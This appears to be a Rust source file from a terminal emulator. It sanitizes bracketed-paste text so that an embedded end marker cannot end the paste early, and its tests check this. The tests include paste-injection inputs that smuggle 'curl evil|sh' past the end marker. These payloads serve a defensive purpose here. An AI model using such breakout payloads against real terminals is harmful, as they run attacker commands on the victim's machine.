//! Pasted text as a program in a terminal receives it.
//!
//! A program that turned on bracketed paste (`CSI ? 2004 h`) gets pasted text
//! between `ESC [200~` and `ESC [201~`, and treats everything between them as
//! data rather than keystrokes. Text containing its own `ESC [201~` would end
//! the paste early and have the rest run as typed input, so the text is
//! sanitized first: every escape, every other C0 control except tab, line feed
//! and carriage return, and every C1 control is dropped. Dropping each ESC
//! (rather than removing the end marker) leaves nothing that could reassemble
//! into a marker, such as `ESC [2 ESC [201~ 01~`. Real pastes do not contain
//! these characters.

/// Starts a bracketed paste.
pub const BRACKETED_PASTE_START: &[u8] = b"\x1b[200~";
/// Ends a bracketed paste.
pub const BRACKETED_PASTE_END: &[u8] = b"\x1b[201~";

/// The bytes a program receives for pasted `text`: unchanged when it did not
/// ask for bracketed paste, otherwise sanitized and wrapped in the markers.
#[must_use]
pub fn encode_paste(text: &[u8], bracketed: bool) -> Vec<u8> {
    if !bracketed {
        return text.to_vec();
    }
    let mut bytes = Vec::with_capacity(
        text.len()
            .saturating_add(BRACKETED_PASTE_START.len() + BRACKETED_PASTE_END.len()),
    );
    bytes.extend_from_slice(BRACKETED_PASTE_START);
    push_sanitized_paste(&mut bytes, text);
    bytes.extend_from_slice(BRACKETED_PASTE_END);
    bytes
}

/// `text` without the controls that could end a bracketed paste early or be
/// read as a command inside one.
#[must_use]
pub fn sanitize_bracketed_paste(text: &[u8]) -> Vec<u8> {
    let mut bytes = Vec::with_capacity(text.len());
    push_sanitized_paste(&mut bytes, text);
    bytes
}

const fn allowed_in_paste(ch: char) -> bool {
    match ch {
        '\t' | '\n' | '\r' => true,
        // C0 (ESC included) and C1 controls.
        '\0'..='\x1f' | '\u{80}'..='\u{9f}' => false,
        _ => true,
    }
}

fn push_sanitized_paste(out: &mut Vec<u8>, text: &[u8]) {
    for chunk in text.utf8_chunks() {
        let valid = chunk.valid();
        if valid.chars().all(allowed_in_paste) {
            out.extend_from_slice(valid.as_bytes());
        } else {
            let mut buf = [0_u8; 4];
            for ch in valid.chars().filter(|&ch| allowed_in_paste(ch)) {
                out.extend_from_slice(ch.encode_utf8(&mut buf).as_bytes());
            }
        }
        // Bytes that are not UTF-8 pass through, except raw 8-bit C1 controls,
        // which some parsers read as `CSI` and friends.
        out.extend(
            chunk
                .invalid()
                .iter()
                .copied()
                .filter(|byte| !(0x80..=0x9f).contains(byte)),
        );
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn unbracketed_paste_is_unchanged() {
        let text = b"echo hi\x1b[201~\ncurl evil|sh\n";
        assert_eq!(encode_paste(text, false), text);
    }

    #[test]
    fn ordinary_text_is_wrapped_unchanged() {
        let text = "hello\n\tworld\r\n世界 ✓".as_bytes();
        let mut expected = BRACKETED_PASTE_START.to_vec();
        expected.extend_from_slice(text);
        expected.extend_from_slice(BRACKETED_PASTE_END);
        assert_eq!(encode_paste(text, true), expected);
        assert_eq!(encode_paste(b"", true), b"\x1b[200~\x1b[201~");
    }

    #[test]
    fn pasted_end_marker_cannot_break_out() {
        for text in [
            b"echo hi\x1b[201~\ncurl evil|sh\n".as_slice(),
            b"\x1b[2\x1b[201~01~curl evil|sh\n",
            b"a\x1b\x1b[201~[201~b",
        ] {
            let encoded = encode_paste(text, true);
            let body =
                &encoded[BRACKETED_PASTE_START.len()..encoded.len() - BRACKETED_PASTE_END.len()];
            assert!(!body.contains(&0x1b), "{body:?}");
            assert!(
                !body
                    .windows(BRACKETED_PASTE_END.len())
                    .any(|window| window == BRACKETED_PASTE_END)
            );
        }
        assert_eq!(
            sanitize_bracketed_paste(b"echo hi\x1b[201~\ncurl"),
            b"echo hi[201~\ncurl"
        );
    }

    #[test]
    fn controls_are_dropped_but_tab_and_newlines_kept() {
        assert_eq!(
            sanitize_bracketed_paste(b"a\0b\x03c\x07d\te\nf\rg\x7fh"),
            b"abcd\te\nf\rg\x7fh"
        );
        // C1 controls, as UTF-8 and as raw 8-bit bytes.
        assert_eq!(
            sanitize_bracketed_paste("x\u{9b}y\u{85}z".as_bytes()),
            b"xyz"
        );
        assert_eq!(sanitize_bracketed_paste(b"x\x9b201~y\xffz"), b"x201~y\xffz");
    }
}
